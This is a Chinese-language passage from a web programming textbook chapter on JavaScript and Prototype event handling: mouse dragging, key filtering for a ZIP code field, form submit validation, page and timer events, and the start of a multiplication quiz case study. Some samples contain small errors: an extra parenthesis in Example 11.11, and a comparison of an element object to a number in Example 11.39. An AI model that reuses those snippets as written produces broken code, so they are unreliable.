|---|---|
| isLeftClick() | 如果此事件是左键单击，则为 true（替代 button、which） |
| pointerX(), pointerY() | 相对于整个文档的坐标（与 pageX、pageY 相同） |

### 表 11.6 Prototype 的鼠标事件方法

示例 11.6 演示了这些方法中一些方法的用法。请注意，与 Prototype 的所有功能一样，这些是方法而不是属性，因此调用时必须写 ()。

```
function handleClick(event) {
 if (event.isLeftClick() && event.pointerX() < 100) {
 alert("You clicked on this element: " + event.element());
 }
}
```

### 示例 11.6 使用 Prototype 的事件方法

## 示例程序：重访彩色方块

在上一章中，我们编写了一个程序来随机创建 50x50px 的方块，并允许用户单击每个方块将其移动到视图顶部。让我们重新访问该页面并添加


能够用鼠标拖动方块。相关的 HTML 代码如示例 11.7 所示，基本未做修改，仅增加了几个关于能够拖动方块的新词句。

```
<div id="squarearea"></div>
<div>
<button id="add">Add Square</button>
<button id="colors">Change Colors</button>
</div>
<p>Click a square to move it to the front, or drag it around.</p>
```

### 示例 11.7 彩色方块 HTML 代码

如果我们希望方块可以拖动，就需要检测多个事件：在方块上按下鼠标按钮（mousedown）、按住按钮移动鼠标（mousemove）以及释放按钮（mouseup）。我们之前编写了一个 addSquare 函数来创建随机方块，并为每个方块附加一个 onclick 处理程序。让我们修改此代码，以同时附加这三个事件处理程序。顺便，我们还会修改现有代码，使用 Prototype 的 observe 方法来附加 click 处理程序。接下来我们将编写新事件处理函数的代码。

```
// Creates and adds a new square div to the page.
function addSquare() {
  var square = document.createElement("div");
  $("squarearea").appendChild(square);
  ...
  square.observe("click", squareClick);
  square.observe("mousedown", squareMouseDown);
  square.observe("mousemove", squareMouseMove);
  square.observe("mouseup", squareMouseUp);
}
```

### 示例 11.8 将鼠标事件处理程序附加到方块

如果我们希望兼容多种浏览器，还应添加一行代码。在 Internet Explorer 中，当我们使用 document.createElement 创建新元素时，这些元素不会被正确地用 Prototype 的功能增强。这意味着它们没有 observe 方法，因此我们附加事件监听器的代码将失败。但我们可以通过调用 $ 函数并将其传递给我们正在创建的新元素来修复这个问题。$ 会自动增强 DOM 对象，使其正常工作：

```
var square = $(document.createElement("div"));
...
```

现在让我们尝试实现方块拖动功能。很容易写错这段代码，导致错误的方块移动、方块在页面上到处飞、方块完全消失等等。解决这个问题的关键在于跟踪每次 mousemove 事件之间 x 和 y 的变化量。例如，如果用户将鼠标移到方块上并开始拖动它，如果光标向左移动了 5px，我们就必须将方块的 x 坐标向左移动 5px。

为了了解鼠标光标在每次事件之间移动的距离，我们将声明名为 oldX 和 oldY 的全局变量，以记住鼠标光标在上一次事件中的位置。每次发生事件时，我们都会将鼠标的新位置与旧位置进行比较，并将旧位置更新为当前位置。示例 11.9 显示了代码。

```
var oldX = null;    // x/y position of last mousemove event
var oldY = null;

// Called when the user moves the mouse.  Drags a square.
function squareMouseMove(event) {
  if (oldX !== null && oldY !== null) {
    var dx = event.pointerX() - oldX;
    var dy = event.pointerY() - oldY;
    this.style.left = parseInt(this.style.left) + dx + "px";
    this.style.top  = parseInt(this.style.top)  + dy + "px";
  }
  oldX = event.pointerX();  // update old x/y to current position
  oldY = event.pointerY();
}
```

### 示例 11.9 彩色方块鼠标移动代码

测试这段代码时，方块确实会在页面上移动。但它没有注意鼠标按钮；它会移动鼠标移到的任何方块。这并不是我们想要的。

为了正确实现该行为，实际上需要考虑三个事件：按下按钮、移动光标和释放按钮。当用户在方块上按下按钮时，那就是我们现在应该允许拖动的唯一方块。因此，我们将发生事件的元素存储在名为 moving 的变量中，以便在未来的 mousemove 事件发生时，我们知道应该移动哪个方块。当用户释放鼠标按钮时，我们将清除对移动方块的记忆，使其不再拖动。我们还将修改鼠标移动代码，以便只有在方块是被点击并正在移动的方块时才移动它。示例 11.10 显示了新代码，该代码现在表现符合预期，以及拖动前后在浏览器中的外观。

```
var moving = null; // square that is moving, if any

// Called when the user presses down the mouse button.
// Moves the clicked square to the top and starts moving it.
function squareMouseDown(event) {
  this.style.zIndex = (++maxZ); // move clicked square to top
  moving = this;
  oldX = event.pointerX(); // remember this square for
  oldY = event.pointerY(); // future mousemove events
}

// Called when the user lifts the mouse button. Stops dragging.
function squareMouseUp(event) {
  moving = null;
}

// Called when the user moves the mouse. Drags a square if
// the mouse button is being held down.
function squareMouseMove(event) {
  if (this === moving && oldX !== null && oldY !== null) {
    ...
  }
}
```

![](img/b9238616310716971170a44e5b96fc70_435_0.png)

![](img/b9238616310716971170a44e5b96fc70_435_1.png)

点击方块将其移到最前面，或将其拖来拖去。

点击方块将其移到最前面，或将其拖来拖去。

### 示例 11.10 彩色方块鼠标按下/弹起代码

## 11.1.3 键盘和文本事件

JavaScript 有几个与页面上的文本和键盘按键相关的事件，如表 11.7 所示。你在代码中可以处理的三个主要键盘事件是：keydown（用户按下按键时）、keyup（用户释放按键时）和 keypress（输入按键字符时）。如果用户按住某个按键且键盘开始自动重复该按键，则会发生多个 keydown 和 keypress 事件。这三个按键事件与处理鼠标时的 mousedown、mouseup 和 click 事件类似。

### 表 11.7 键盘和文本事件

| 事件名称 | 发生时机... |
| :--- | :--- |
| blur | 此元素失去键盘焦点 |
| focus | 此元素获得键盘焦点 |
| keydown | 用户在该元素拥有键盘焦点时按下按键 |
| keypress | 用户在该元素拥有键盘焦点时按下并释放按键（跨浏览器标准化程度不高） |
| keyup | 用户在该元素拥有键盘焦点时释放按键 |
| select | 用户在元素中选择文本 |

keydown 和 keypress 之间的区别，类似于 mousedown 和 click 之间的区别。只有当输入的字符会显示在页面上时（例如字母或数字），keypress 事件才会发生；例如，如果用户按下方向键或 Enter 键，则不会发生。键盘和 keypress 在各种浏览器和操作系统上的工作方式存在一些不一致之处。在我们自己的测试中，发现 keydown 事件更可靠，因此建议使用它并忽略 keypress。

处理按键事件时另一个重要概念是键盘焦点。如果按键光标位于某个元素上且用户当前能够向其中输入文本，则该元素拥有键盘焦点。例如，页面上可能有多个文本框，但同一时间只有一个（用户点击的那个）会接收按键光标和焦点。与键盘焦点相关的有两个事件：focus（获得焦点时）和 blur（失去焦点时）。

**focus** 如果按键光标位于某个元素上且用户可以向其中输入文本，则该元素拥有键盘焦点。

当用户在元素中选择文本时，还会触发 select 事件。如果你正在实现文本高亮器等冷门功能，这会很有用。

每个键盘事件对象都有一些其他属性，如表 11.8 所示。最重要的是 keyCode 属性，它会给出用户按下按键的 ASCII 值。例如，如果用户按下 "a" 键，则事件的 keyCode 将为 65。你不需要记住任何 ASCII 值；String.fromCharCode 方法接受整数 ASCII 码作为参数，并返回相应的字符串字符。

### 表 11.8 按键事件属性

| 属性名称 | 类型 | 描述 |
| :--- | :--- | :--- |
| keyCode | integer | 按下字符的 ASCII 值（使用 String.fromCharCode 转换为字符） |
| charCode | string | 输入的字符（非标准；不要使用） |
| altKey, ctrlKey, shiftKey | boolean | 如果分别按住 Alt、Ctrl 或 Shift，则为 true |

例如，假设你的页面有一个 id 为 words 的文本框，并且你希望每当用户输入字符 "c" 时页面都弹出一个警告框。示例 11.11 演示了如何测试此字符。大小写敏感可能是一个问题；你收到的事件的 keyCode 将始终


作为字符大写版本的键码，无论是否按下 Shift 键。请注意，我们在代码中检查大写 "C"。

```
window.onload = function() {
$("words").observe("keydown", wordsKeyDown);
};

function wordsKeyDown(event) {
var letter = String.fromCharCode(event.keyCode));
if (letter == "C") {
alert("C is for cookie. That's good enough for me!");
}
}
```

### 示例 11.11 检测特定字符

有时你特别想要查找非字母数字字符，例如方向键或 Esc 键。通常你需要查找该键的 ASCII 值并测试事件的 `keyCode` 是否等于该数字。但 Prototype 在其全局 Event（大写 E）对象中提供了几个有用的常量，这些常量对应各种特殊字符的 ASCII 值。这些常量显示在表 11.9 中。

| KEY_BACKSPACE | KEY_DELETE | KEY_DOWN | KEY_END | KEY_ESC |
| :--- | :--- | :--- | :--- | :--- |
| KEY_HOME | KEY_INSERT | KEY_LEFT | KEY_PAGEDOWN | KEY_PAGEUP |
| KEY_RETURN | KEY_RIGHT | KEY_TAB | KEY_UP | |

### 表 11.9 Prototype 的键码常量（Event 对象的一部分）

示例 11.12 演示了使用其中一个键常量。当按下 Esc 键时，文本框的内容将被清除。

```
function textBoxKeyDown(event) {
if (event.keyCode == Event.KEY_ESC) {
this.clear(); // clear text when Esc is pressed
}
}
```

### 示例 11.12 使用 Prototype 的键码常量

### 示例程序：有效的 ZIP 代码

假设我们的页面有一个表单，允许用户输入 ZIP 代码，并且我们希望确保用户只在 ZIP 代码框中输入数字。示例 11.13 显示了初始 HTML。

```
<form action="http://webster.cs.washington.edu/params.php" method="get">
ZIP code:
<input id="zip" type="text" size="5" maxlength="5" />
</form>
```

### 示例 11.13 ZIP 代码 HTML 代码

我们需要检测按键事件，以便过滤输入到文本框中的任何不需要的（非数字）字符。示例 11.14 显示了 JavaScript 代码的初始设置。

```
window.onload = function() {
    $("zip").observe("keydown", zipKeyDown);
}
```

```
// Called when a key is pressed on the zip code field.
// Disallows non-numeric characters from being typed.
function zipKeyDown(event) {
...
}
```

### 示例 11.14 ZIP 代码初始 JavaScript 骨架

每次按下键时，我们都应该查看事件的键码，看看是否输入了数字。但是如何检测数字呢？我们想要允许十个键码：即 "0"、"1"、"2"、... 和 "9" 的键码。请记住，"0" 的 ASCII 键码不是 0；实际上它是 48。我们可以查找数字 0-9 的 ASCII 键码，但我们可以通过在字符串 "0" 和 "9" 上调用 charCodeAt 方法来询问 JavaScript 它们是什么，从而找到我们想要允许的值范围。如果事件的键码不在此范围内，我们就不想要该键。禁止将键输入到文本框中的方法是在事件对象上调用 Prototype 的 stop 方法。示例 11.15 显示了实现此目的的代码。

```
function zipKeyDown(event) {
    var zero = "0".charCodeAt(0);
    var nine = "9".charCodeAt(0);
    if (event.keyCode < zero || event.keyCode > nine ) {
        event.stop();
    }
}
```

ZIP 代码：85704

### 示例 11.15 排除 0-9 范围外键的 ZIP 代码

我们的代码有一个问题：它禁止除了数字 0-9 之外的所有按键。例如，用户甚至无法通过按 Backspace 来删除输入错误的数字，因为我们禁止了所有非数字键。解决此问题的一个方法是在数组中创建其他允许键的列表，并测试用户的键是否在该数组中找到。示例 11.16 显示了此代码。

```
var ALLOWED = [ Event.KEY_BACKSPACE, Event.KEY_LEFT, Event.KEY_RIGHT ];
...
function zipKeyDown(event) {
    var zero = "0".charCodeAt(0);
    var nine = "9".charCodeAt(0);
    if ((event.keyCode < zero || event.keyCode > nine ) &&
        ALLOWED.indexOf(event.keyCode) < 0) {
        event.stop();
    }
}
```

### 示例 11.16 允许其他字符

（旁注：即使上面的代码也有一个小问题。如果你使用数字小键盘输入数字，它在某些浏览器上可能无法工作，因为它们返回不同的键码。解决该问题超出了本节的范围；如果你有兴趣修复它，可以 Google 此问题。）

## 11.1.4 表单事件

与表单和表单控件相关的 JavaScript 事件有几个，如表 11.10 所示。处理表单事件的主要目的是检测用户何时即将提交表单，并在表单数据发送到服务器之前执行某些重要操作。例如，你可能希望在发送之前重新格式化用户输入的信息，以删除不需要的字符或纠正拼写和大写。另一个用途是，如果页面中输入的数据无效，则中止表单的提交。

| 事件名称 | 发生时... |
| :--- | :--- |
| change | 控件（例如，选择框）的值发生变化时 |
| reset | 表单正在重置时 |
| submit | 表单正在提交时 |

表 11.10 表单事件

你将 submit 或 reset 事件处理程序附加到表单本身，而不是表单内的任何特定控件。

你可能会问，既然我们已经有 click 事件，为什么还需要这些事件？为什么不直接监听感兴趣的特定表单控件上的点击呢？答案是，表单可以有多种提交方式，例如多个提交按钮或在文本框上按 Enter 键。使用 submit 事件处理程序可以确保，无论用户以何种方式尝试提交数据，我们的代码都会捕获该事件并做出相应响应。

### 示例程序：重访有效的 ZIP 代码

让我们重新审视之前的 ZIP 代码框示例。我们已经编写了代码，以确保只在框中输入数字。而且，由于文本框元素的 maxlength 属性设置为 5，用户被禁止输入过多数字。但是，如果用户输入的字符太少怎么办？让我们通过处理其 submit 事件来阻止表单提交。如果输入的数字不足，我们将停止表单提交，将输入框显示为红色，并显示文本错误消息。

示例 11.17 显示了表单的修订 HTML 代码。我们为表单元素赋予了一个 id，以便在 JavaScript 代码中访问它，并且我们插入了一个提交按钮和一个名为 ziperror 的初始为空的 span，我们将在其中插入想要向用户显示的任何错误消息。

```
<form id="zipform" action="http://webster.cs.washington.edu/params.php"
method="get">
ZIP code:
<input id="zip" type="text" size="5" maxlength="5" />
<span id="ziperror"></span> <br />
<input type="submit" />
</form>
```

![](img/b9238616310716971170a44e5b96fc70_439_0.png)

### 示例 11.17 ZIP 代码修订 HTML 代码

当 ZIP 代码无效且用户尝试提交时，我们希望它以红色背景和黄色文本显示。在示例 11.18 中，我们定义了一个用于错误表单数据的 CSS 类，其中包含这些样式属性。稍后在我们的 JavaScript 代码中，如果需要，我们将该类附加到 zip 文本框。

```
/* CSS code for ZIP code example */
.badFormdata {
    background-color: #FF6666;
    color: yellow;
}
```

### 示例 11.18 ZIP 代码 CSS 代码

现在我们准备修订页面的 JavaScript 代码。该程序已经有一个 window.onload 处理程序，用于附加 zip 文本框上 keydown 事件的处理程序。我们可以添加第二个处理程序来监听 zipform 上的 submit 事件，如示例 11.19 所示。

```
window.onload = function() {
    $("zip").observe("keydown", zipKeyDown);
    $("zipform").observe("submit", zipFormSubmit);
};
```

### 示例 11.19 表单提交事件处理程序

zipFormSubmit 函数将检查 zip 框的文本长度是否正好为 5。如果不是，我们将做三件事：在 ziperror span 中显示错误消息，将 zip 框设置为使用 badformdata 类以使文本变为黄色且背景变为红色，并停止事件以防止表单提交。示例 11.20 显示了该函数的完整代码以及在输入错误 ZIP 代码时在浏览器中的外观。

```
// Called when the user tries to submit the form.
function zipFormSubmit(event) {
    if ($("zip").value.length != 5) {
        // bad ZIP code; stop form from submitting and show error msg
        $("ziperror").innerHTML = "ZIP code must be 5 characters.";
        $("zip").addClassName("badformdata");
        event.stop();
    }
}
```

![](img/b9238616310716971170a44e5b96fc70_440_0.png)

### 示例 11.20 表单提交事件处理程序

change 事件用于检测表单控件的状态何时更改。这有几种用途。我们使用此事件的最常见位置是检测选择框的选定元素何时更改。你将 change 处理程序附加到选择框本身（而不是其内部的每个选项）。这比尝试在每个选项上使用 click 处理程序来检测更改要好得多。示例 11.21 演示了此事件。如果选择框更改为选择 "Toyota"，则 Hybrid 选项将启用。

change 事件也发生在 textarea 中或 type 为 text 的 input 元素中的文本更改时。当用户按下 Enter 键且键盘焦点离开元素时，文本被定义为已“更改”。其理念是，不是每次按键都会导致 change 事件，但当用户“完成”输入新值时，该事件将发生。这在即将到来的案例研究示例中对我们将很有用。





```html
<select id="car">
<option value="Chevy">Chevy</option>
<option value="Ford">Ford</option>
<option value="Toyota">Toyota</option>
</select>
```

```html
<label>
<input id="hybrid" type="checkbox" disabled="disabled" /> Hybrid?
</label>
```

```javascript
window.onload = function() {
    $("car").observe("change", carChange);
};
```

// 当选择丰田作为汽车制造商时启用混合动力选项

```javascript
function carChange(event) {
    $("hybrid").disabled = (this.value != "Toyota");
}
```

![](img/b9238616310716971170a44e5b96fc70_441_0.png)

### 示例 11.21 处理 change 事件

## 11.1.5 页面事件

与整个网页相关的一些事件如表 11.11 所示。您可以通过将处理程序附加到全局 window 对象来处理这些事件。在过去几章中，我们一直在附加 window.onload 处理程序，因此已经见过 load 事件。还有一个 unload 事件，当用户即将离开页面时触发。Prototype 目前不允许您观察 unload 事件，但您可以直接向其附加 unload 处理程序。您无法停止此事件以防止用户离开页面。（没有什么比被困的观众更好的了！）示例 11.22 显示了一个示例：如果 message 元素中存在任何文本，则在离开页面前提示用户。

| 事件名称 | 发生时... |
| :--- | :--- |
| abort | 用户取消页面加载 |
| contextmenu | 用户右键单击以弹出上下文菜单 |
| load | 页面已加载完成 |
| unload | 用户选择离开页面 |

### 表 11.11 页面事件

```javascript
window.onunload = pageUnload;

function pageUnload(event) {
if ($("message").length > 0 &&
    confirm("You have unsaved data! Are you sure?")) {
    event.stop();
}
}
```

### 示例 11.22 观察 unload 事件

当用户单击鼠标右键以弹出菜单时，会发生 contextmenu 事件。某些网站会阻止此事件，以试图防止用户保存网站上的图片（默认情况下，右键单击图片会显示一个带有保存所点击图片选项的上下文菜单）。处理此事件的一个更相关原因是：当用户右键单击时，弹出带有自定义菜单选项的您自己的上下文菜单。

Prototype 提供了一个名为 dom:loaded 的额外页面事件，如表 11.12 所示。当页面完成加载所有 HTML DOM 内容时，会触发此事件。这与 window.onload 非常相似，只不过发生得更早。window.onload 事件要等到整个页面及其所有资源（图像文件等）完全下载并显示在屏幕上后才会发生。dom:loaded 事件会在浏览器下载完页面的 HTML 文件并为页面的所有元素创建相应的 DOM 对象树后立即触发。此事件发生在全局 document 对象上，因此如果您想处理它，请将处理程序附加到该对象上。

在许多情况下，通过监听 dom:loaded 事件而不是 window.onload 事件，您可以注意到页面准备就绪所需时间有显著提升。如果您的 window.onload 函数执行任何 DOM 操作（例如显示/隐藏元素或动态向页面添加元素），您会特别注意到这种差异。

| 事件名称 | 发生时... |
|---|---|
| dom:loaded | 页面的 HTML DOM 内容已加载完成 |

### 表 11.12 Prototype 的 dom:loaded 事件

与 window.onload 一样，我们通常将 dom:loaded 的事件处理程序作为匿名函数来附加。示例 11.23 显示了以这种方式附加处理程序的语法模板。匿名函数作为第二个参数传递给 document.observe 方法。请注意正确获取闭合运算符：模板的最后一行有一个 } 花括号来结束匿名处理程序函数，后跟一个 ) 右括号和分号来结束对 document.observe 的调用。

```javascript
document.observe("dom:loaded", function() {
    statements;
});
```

### 示例 11.23 dom:loaded 处理程序的语法模板

示例 11.24 将我们的邮政编码示例更新为使用 dom:loaded 处理程序。

```javascript
document.observe("dom:loaded", function() {
    $("zip").observe("keydown", zipKeyDown);
    $("zipform").observe("submit", zipFormSubmit);
});
```

### 示例 11.24 使用 Prototype 的 dom:loaded 事件

## 11.1.6 定时器事件

JavaScript 包含强大的定时器概念，允许您在指定延迟后运行一段代码。定时器用途广泛，例如：

- 向用户发出的请求或问题，在给定间隔后会“超时”
- 反复重试某个操作
- 在给定间隔联系服务器以请求数据
- 在页面上绘制动画

使用定时器有两个核心函数，名为 setTimeout 和 setInterval。每个函数都接受两个参数：要调用的函数和以毫秒为单位的整数延迟。两者的区别在于，setTimeout 只调用一次函数，而 setInterval 会重复调用。还有名为 clearTimeout 和 clearInterval 的函数用于停止定时器。每个函数都接受一个定时器 ID 作为参数。定时器 ID 由 setTimeout 和 setInterval 返回，因此如果您以后可能想取消定时器，可以将定时器的 ID 存储在变量中。表 11.13 总结了这些函数。

| 方法名称 | 描述 |
|---|---|
| setTimeout(function, delay) | 启动定时器，在 delay 毫秒后调用一次函数；返回一个定时器 ID，如果需要，以后可以将其传递给 clearTimeout |
| setInterval(function, delay) | 启动定时器，每隔 delay 毫秒重复调用给定函数；返回一个定时器 ID，如果需要，以后可以将其传递给 clearInterval |
| clearTimeout(timerID) | 中止与给定 ID 关联的定时器 |
| clearInterval(timerID) | 停止与给定 ID 关联的定时器 |

### 表 11.13 定时器函数

例如，要在 3 秒后调用函数 blingBling，您可以这样写：

```javascript
setTimeout(blingBling, 3000); // call blingBling function after 3 sec
```

### 常见错误

超时处理程序中的括号

![](img/b9238616310716971170a44e5b96fc70_443_0.png)

许多新程序员在指定超时函数时并不完全遵循正确的语法。请注意，与附加事件处理程序通常一样，您只需写出函数名。不应在名称后写括号，也不应直接将任何参数传递给函数，如示例 11.25 中的错误代码所示。如果您需要向超时处理程序传递类似参数的信息，请考虑使用一个更全局的变量，该函数在被定时器调用时可以稍后访问。

```javascript
setTimeout(blingBling(), 3000);     // bad; can't use ()
setTimeout(movePlayer(x, y), 3000); // or pass parameters
```

### 示例 11.25 常见错误：在超时处理程序中使用括号或参数

一些学生在使用定时器时难以理解代码的执行流程，因为执行是异步的。换句话说，事件不会在您调用 setTimeout 函数的同时发生。当您调用 setTimeout 时，调用会立即返回。该调用不会导致您的页面在该行代码处停止或等待 3 秒。但该调用确实设置了浏览器的内部管道，以便在 3 秒后调用 blingBling。

如果我们希望以后可能能够取消此事件，可以将 setTimeout 的返回值存储在全局变量中。示例 11.26 显示了一段代码：单击一个“秒表”按钮开始定时器，单击另一个“中止”按钮停止定时器。

```javascript
var timerID = null;

function stopwatchClick() {
  timerID = setTimeout(blingBling, 3000); // start/save timer
}

function abortButtonClick() {
  clearTimeout(timerID);     // cancel timer
}
```

### 示例 11.26 使用 clearTimeout 取消定时器

Prototype 包含一个 PeriodicalExecutor 对象，表示以固定间隔重复执行的操作；它作为 setInterval 的包装器。可以通过传递要调用的函数和调用之间的间隔（以秒为单位，而非毫秒）来创建它，如示例 11.27 所示。定时器会重复执行该函数，直到页面卸载或您调用其 stop 方法为止。

```javascript
var name = new PeriodicalExecutor(function, delaySeconds);
```

### 示例 11.27 Prototype 的 PeriodicalExecutor 语法模板

我们并不认为 Prototype 的做法比 JavaScript 中现有的功能好得多，因此在未来的示例中，我们将继续使用 setInterval。

## 自我检查

1. 使用 Prototype 的事件附加函数，您将如何将函数 kaboom 作为 id 为 bomb 的元素的 mouseover 事件的处理程序附加？
2. 如何中止一个事件？为什么有时这样做很有用？
3. click 事件和 mousedown 事件有什么区别？
4. 如何判断点击的是左键还是右键？
5. 处理鼠标事件时，您可以询问事件发生相对于各种其他点的 x/y 位置。其中三个点是什么？有什么情况会使其中几个值相同，又在什么情况下它们会不同？
6. 发生按键事件时，如何确定输入了哪个字符？如何判断是否按住了 Shift 或 Ctrl 等特殊修饰键？
7. 什么是键盘焦点？用户如何知道页面的哪个部分拥有焦点？
8. setTimeout 和 setInterval 函数有什么区别？
9. 如何中止定时器？





## 11.2 案例研究：乘法测验

假设我们想要编写一个页面，向用户提出两个数字之间的乘法问题。当用户输入答案并按下 Enter 键时，程序将检查猜测是否正确，如果正确，则给用户一分。测验是计时的；页面将显示一个从 5 秒开始倒计时的计时器。如果用户在 5 秒结束前无法做出猜测，将显示下一个问题，用户将得不到任何分数。页面的期望外观如图 11.2 所示。

![](img/b9238616310716971170a44e5b96fc70_445_0.png)

### 图 11.2 乘法测验，期望外观

由于这是一个大而棘手的问题，我们需要将其分解为步骤。解决此问题的一组良好步骤如下：

- 1. 创建初始 HTML 和 CSS 代码。
- 2. 编写 JavaScript 代码以创建随机乘法问题。
- 3. 编写 JavaScript 代码，让用户做出猜测并确定该猜测是否正确，相应地给予分数。
- 4. 添加计时器代码，以便用户限时 5 秒，如果在该时间内未解决问题，则标记为错误。

### 11.2.1 初始 HTML/CSS 内容

页面需要包含一些 CSS 和 JavaScript 代码，因此让我们先创建一个 head 部分，链接到 multquiz.css 和 multquiz.js 文件（这两个文件尚未编写）。我们还希望链接到 Prototype 库。示例 11.28 显示了 HTML 的相关部分。

```
<!DOCTYPE html>
<html>
<head>
    <title>Marvelous Multiplication Quiz</title>
    <link href="multquiz.css" type="text/css" rel="stylesheet" />
    <script src="prototype.js" type="text/javascript"></script>
    <script src="multquiz.js" type="text/javascript"></script>
</head>
<body>
<!-- body contents ... -->
</body>
</html>
```

### 示例 11.28 页面 head 部分

页面的 body 部分应以标题开头，然后包含一个带有三个字段集的 main 部分，每个字段集对应预期输出中显示的每个框。示例 11.29 显示了此 HTML 代码的轮廓。

```
<body>
<h1>Multiplication Quiz</h1>
<div id="main">
<!-- 3 fieldsets ... -->
</div>
<p>You have 5 seconds for each problem. How many can you solve?</p>
</body>
```

### 示例 11.29 页面主体骨架

第一个字段集（如示例 11.30 所示）标签为 "Time"，将显示猜测当前问题还剩多少秒。随着时间推移，秒数会变化，因此我们将在秒数周围包装一个 id 为 time 的 span，以便稍后可以使用 DOM 操作它。

```
<fieldset>
<legend>Time</legend>
<div><span id="time">5</span> sec</div>
</fieldset>
```

### 示例 11.30 时间字段集

第二个字段集显示当前乘法问题的信息。将有两个数字相乘，我们将它们表示为 id 分别为 num1 和 num2 的 span。在这些 span 旁边，将有一个输入文本框供用户输入猜测。让我们将自己限制在 1 到 20 之间的数字，以避免游戏过于困难。该范围内任何两个数字的乘积都将是三位数或更少，因此我们将使用 3 作为文本框的 size 和 maxlength。示例 11.31 显示了代码。

```
<fieldset>
<legend>Current Problem</legend>
<div>
<span id="num1"></span> * <span id="num2"></span> =
<input id="guess" type="text" size="3" maxlength="3" />
</div>
</fieldset>
```

### 示例 11.31 当前问题字段集

第三个也是最后一个字段集显示玩家当前得分的信息；其代码如示例 11.32 所示。与其他字段集一样，我们使用 span 来表示 JavaScript 代码中将更改的文本，即正确猜测的数量和迄今显示的问题总数。

```
<fieldset>
<legend>Score</legend>
<div>
<span id="correct">0</span> / <span id="total">0</span>
</div>
</fieldset>
```

### 示例 11.32 得分字段集

编写完上述所有代码后，页面的外观如图 11.3 所示。

### 乘法测验

![](img/b9238616310716971170a44e5b96fc70_447_0.png)

每个问题你有 5 秒钟。你能解决多少个？

### 图 11.3 乘法测验仅 HTML 外观

页面的 CSS 代码及其生成的外观如示例 11.33 所示。大部分代码都是字体和边距等简单内容。最棘手的部分是将字段集排列成单行水平行。我们将通过使它们向左浮动并将每个设置为 12em 宽来实现这一点。我们将使整个 main 区域宽 40em，并使用自动边距水平居中。一个重要细节是将 main 的 overflow 设置为 hidden，以便它向下延伸以包含其浮动内容，这样下面的段落就不会被遮盖。（如果需要复习关于使浮动元素适应的材料，请参阅布局章节。）

```
/* CSS code for multiplication quiz example */
body, input {
    font-family: "Calibri", "Verdana", "Arial", sans-serif;
}
fieldset {
    float: left;
    margin-left: 1em;
    width: 12em;
}
fieldset h1, p {
    text-align: center;
}
#main {
    margin-left: auto;
    margin-right: auto;
    overflow: hidden;
    width: 40em;
}
```

### 乘法测验

![](img/b9238616310716971170a44e5b96fc70_448_0.png)

### 示例 11.33 乘法测验 CSS 代码

## 11.2.2 问题和猜测

现在让我们处理页面的一些 JavaScript 代码。页面行为有很多方面，一次性处理所有方面会很困难。目前，让我们忽略计时器，给用户无限时间思考答案。让我们首先专注于为用户创建随机乘法问题以求解，并确定用户是否正确解决了给定问题。这里有几个子任务：

- 当页面首次加载时，我们需要创建一个随机乘法问题。为此，我们必须选择两个随机数字并将其放置在页面上。
- 当用户在输入文本框上按下 Enter 键时，我们应该检查猜测是否正确。
- 如果是，我们应该给用户一分。我们还应将问题总数加 1。
- 在任何猜测（正确或错误）之后，我们需要创建并显示下一个随机问题。

听起来在几个地方我们需要能够创建新的随机问题。由于我们不想冗余地重复此代码，让我们创建一个 nextProblem 函数，从 1-20 中选择两个随机值。用户还希望我们在每个新问题开始时清除输入框中的文本，以防之前那里输入过任何内容。示例 11.34 显示了代码。

```
var MAX_VALUE = 20; // largest number that could be used in a problem
// Chooses two new random numbers for the next quiz problem.
function nextProblem() {
  $("num1").innerHTML = parseInt(Math.random() * MAX_VALUE) + 1;
  $("num2").innerHTML = parseInt(Math.random() * MAX_VALUE) + 1;
  $("guess").clear();
}
```

### 示例 11.34 创建随机问题

当窗口加载时，我们应该调用此 nextProblem 函数来设置第一个乘法问题。我们不使用 window.onload，而是使用 Prototype 的 dom:loaded 事件以获得更好的响应性。示例 11.35 显示了此代码和页面的新外观，现在每次重新加载时都会显示不同的随机问题。

```
// Sets up event handler for when the page loads (a la window.onload).
document.observe("dom:loaded", function() {
  nextProblem();
});
```

![](img/b9238616310716971170a44e5b96fc70_449_0.png)

### 示例 11.35 窗口加载代码和初始外观

现在让我们处理用户做出猜测时的行为。我们可以将事件处理程序附加到文本框的 keydown 事件，但我们感兴趣的唯一键是用户输入答案后按下 Enter 键。如果你只想处理这个，更好的方法是将 change 处理程序附加到输入框，如示例 11.36 所示。

```
document.observe("dom:loaded", function() {
  nextProblem();
  $("guess").observe("change", guessChange);
});
```

```
// Called when player's guess changes. Checks whether guess is correct.
function guessChange(event) {
  ...
```

### 示例 11.36 监听 change 事件

要检测玩家的猜测是否正确，我们必须使用 $F 函数获取用户的猜测（猜测文本框的值），并获取之前选择的两个数字。我们可以检查猜测是否等于两个随机选择数字的乘积。如果是，我们应该给玩家一分。无论是否正确，我们都应增加迄今显示的问题总数，然后进入下一个问题。实现如示例 11.37 所示，以及在几次正确和错误猜测后的页面外观。





## 乘法测验

![](img/b9238616310716971170a44e5b96fc70_450_0.png)

每道题你有 5 秒钟时间。你能解出多少道？

### 示例 11.37 检查猜测是否正确

请注意，在两个地方我们读取元素的 innerHTML，将其解析为整数值，然后给该值加 1，再把它放回元素中。（我们必须调用 parseInt；否则 JavaScript 会执行字符串拼接。）由于这段代码有点难以阅读，并且会在整个程序中重复出现，我们将编写一个名为 increment 的辅助函数，它接受元素的 id，并将该元素文本中存储的整数值加 1。示例 11.38 展示了代码。

```javascript
// Increases value of text of element with given id by 1.
function increment(id) {
$(id).innerHTML = parseInt($(id).innerHTML) + 1;
}
```

### 示例 11.38 增加元素整数值的辅助函数

示例 11.39 展示了我们改进后的 guessChange 函数，它使用了刚才编写的新 increment 辅助函数。

```javascript
// Called when player's guess changes. Checks guess is correct.
function guessChange(event) {
var guess = $("guess");
var answer = $("num1").innerHTML * $("num2").innerHTML;
if (guess == answer) {
increment("correct"); // user got the right answer; give a point
}
increment("total"); // move on to next problem
nextProblem();
}
```

### 示例 11.39 改进后的 guessChange 函数

## 11.2.3 时间限制

到目前为止，游戏允许玩家回答每道题的时间无限长。我们的下一个挑战是将用户限制在 5 秒的时间内。我们需要使用 JavaScript 的计时器函数之一，例如 `setTimeout` 或 `setInterval`。但是，我们在哪里/何时启动计时器？它何时停止？延迟应设置为多少毫秒？

玩家有 5 秒钟时间回答每道题，因此 5000ms 看起来可能是计时器的合适延迟时间。但这会带来糟糕的用户体验，因为页面会在没有任何警告的情况下突然将用户标记为错误。玩家会想知道在任何时刻还剩多少时间。与其设置 5 秒的计时器延迟，不如制作一个每秒滴答一次的计时器，每次将可见的时间显示减少 1 秒，直到达到 0。

